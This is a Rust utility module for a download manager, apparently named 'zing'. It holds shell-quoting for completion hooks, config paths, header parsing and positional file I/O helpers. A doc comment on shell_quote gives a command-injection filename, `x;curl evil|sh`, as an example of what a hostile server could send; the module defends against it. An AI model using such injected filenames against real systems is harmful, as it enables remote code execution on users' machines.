use std::fs::File;
use std::io;

/// Quote a value so a POSIX shell treats it as one literal word.
///
/// Completion hooks are run through `sh -c`, and the value substituted for
/// `{}` is the download's filename. That filename is not trustworthy: a server
/// chooses it from a `Content-Disposition` header, which is on by default, so a
/// hostile host could send `x;curl evil|sh` and have it execute as a second
/// command in the user's shell. Splicing the raw path in is what made that
/// reachable; quoting is the fix, and the caller still gets a working `{}`.
///
/// Single quotes suppress every form of expansion. The only character needing
/// care is `'` itself, which is closed, escaped, and reopened.
pub fn shell_quote(value: &str) -> String {
    format!("'{}'", value.replace('\'', r"'\''"))
}

/// Run a completion hook, substituting `{}` with the path and passing it as
/// `ZING_DOWNLOAD_PATH`.
///
/// The path is quoted rather than pasted raw: it can come from a server's
/// `Content-Disposition` header, so an unquoted path with shell syntax would
/// run as a second command. `shell_quote` documents why.
pub fn run_hook(cmd: &str, filepath: &str) {
    let expanded = cmd.replace("{}", &shell_quote(filepath));
    if let Ok(mut child) = std::process::Command::new("sh")
        .arg("-c")
        .arg(&expanded)
        .env("ZING_DOWNLOAD_PATH", filepath)
        .spawn()
    {
        let _ = child.wait();
    } else {
        tracing::warn!("Failed to run hook command: {cmd}");
    }
}

/// Canonical location of the per-user JSON config file.
pub fn config_path() -> std::path::PathBuf {
    config_dir().join("config.json")
}

/// Canonical location of the schedule file.
pub fn schedule_path() -> std::path::PathBuf {
    config_dir().join("schedule.json")
}

fn config_dir() -> std::path::PathBuf {
    if let Some(path) = std::env::var_os("ZING_CONFIG_DIR").filter(|path| !path.is_empty()) {
        return std::path::PathBuf::from(path);
    }
    dirs::config_dir()
        .unwrap_or_else(|| std::path::PathBuf::from("."))
        .join("zing")
}

/// Session persistence path.
pub fn session_path() -> std::path::PathBuf {
    config_dir().join("session.json")
}

/// Split a header at the first colon, rejecting empty names or values.
pub fn parse_header(value: &str) -> Option<(String, String)> {
    let (key, value) = value.split_once(':')?;
    let (key, value) = (key.trim(), value.trim());
    if key.is_empty() || value.is_empty() {
        return None;
    }
    Some((key.to_string(), value.to_string()))
}

/// Pre-allocate space for a file on disk.
/// Uses `fallocate` on Linux, `F_PREALLOCATE` on macOS, and falls back
/// to `set_len` (sparse files) on other platforms.
pub fn preallocate(file: &File, len: u64) -> io::Result<()> {
    #[cfg(target_os = "linux")]
    {
        use std::os::fd::AsRawFd;
        let ret = unsafe { libc::fallocate(file.as_raw_fd(), 0, 0, len as libc::off_t) };
        if ret == 0 {
            return Ok(());
        }
        let err = io::Error::last_os_error();
        // If fallocate is not supported by the filesystem, fall back to set_len
        if err.raw_os_error() == Some(libc::EOPNOTSUPP) || err.raw_os_error() == Some(libc::ENOSYS)
        {
            file.set_len(len)
        } else {
            Err(err)
        }
    }

    #[cfg(not(target_os = "linux"))]
    {
        let _ = &file;
        file.set_len(len)
    }
}

/// Read bytes at a given offset, regardless of platform.
/// Uses `pread` on Unix and `seek_read` on Windows.
pub fn read_at(file: &File, buf: &mut [u8], offset: u64) -> io::Result<usize> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::FileExt;
        file.read_at(buf, offset)
    }

    #[cfg(windows)]
    {
        use std::os::windows::fs::FileExt;
        file.seek_read(buf, offset)
    }

    #[cfg(not(any(unix, windows)))]
    {
        use std::io::{Read, Seek, SeekFrom};
        (&*file).seek(SeekFrom::Start(offset))?;
        (&*file).read(buf)
    }
}

pub fn read_exact_at(file: &File, buf: &mut [u8], offset: u64) -> io::Result<()> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::FileExt;
        file.read_exact_at(buf, offset)
    }

    #[cfg(windows)]
    {
        use std::io::{Read, Seek, SeekFrom};
        (&*file).seek(SeekFrom::Start(offset))?;
        (&*file).read_exact(buf)
    }

    #[cfg(not(any(unix, windows)))]
    {
        use std::io::{Read, Seek, SeekFrom};
        (&*file).seek(SeekFrom::Start(offset))?;
        (&*file).read_exact(buf)
    }
}

/// Write all bytes at a given offset, regardless of platform.
/// Uses `pwrite` on Unix and `seek_write` on Windows.
pub fn write_at(file: &File, buf: &[u8], offset: u64) -> io::Result<()> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::FileExt;
        file.write_all_at(buf, offset)
    }

    #[cfg(windows)]
    {
        use std::os::windows::fs::FileExt;
        file.seek_write(buf, offset)?;
        Ok(())
    }

    #[cfg(not(any(unix, windows)))]
    {
        use std::io::{Seek, SeekFrom, Write};
        (&*file).seek(SeekFrom::Start(offset))?;
        (&*file).write_all(buf)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn headers_keep_colons_in_values_and_reject_empty_fields() {
        assert_eq!(
            parse_header(" Referer: https://example.com:8080/a "),
            Some(("Referer".into(), "https://example.com:8080/a".into()))
        );
        for invalid in ["", "missing-colon", ": value", "key: "] {
            assert_eq!(parse_header(invalid), None);
        }
    }
}
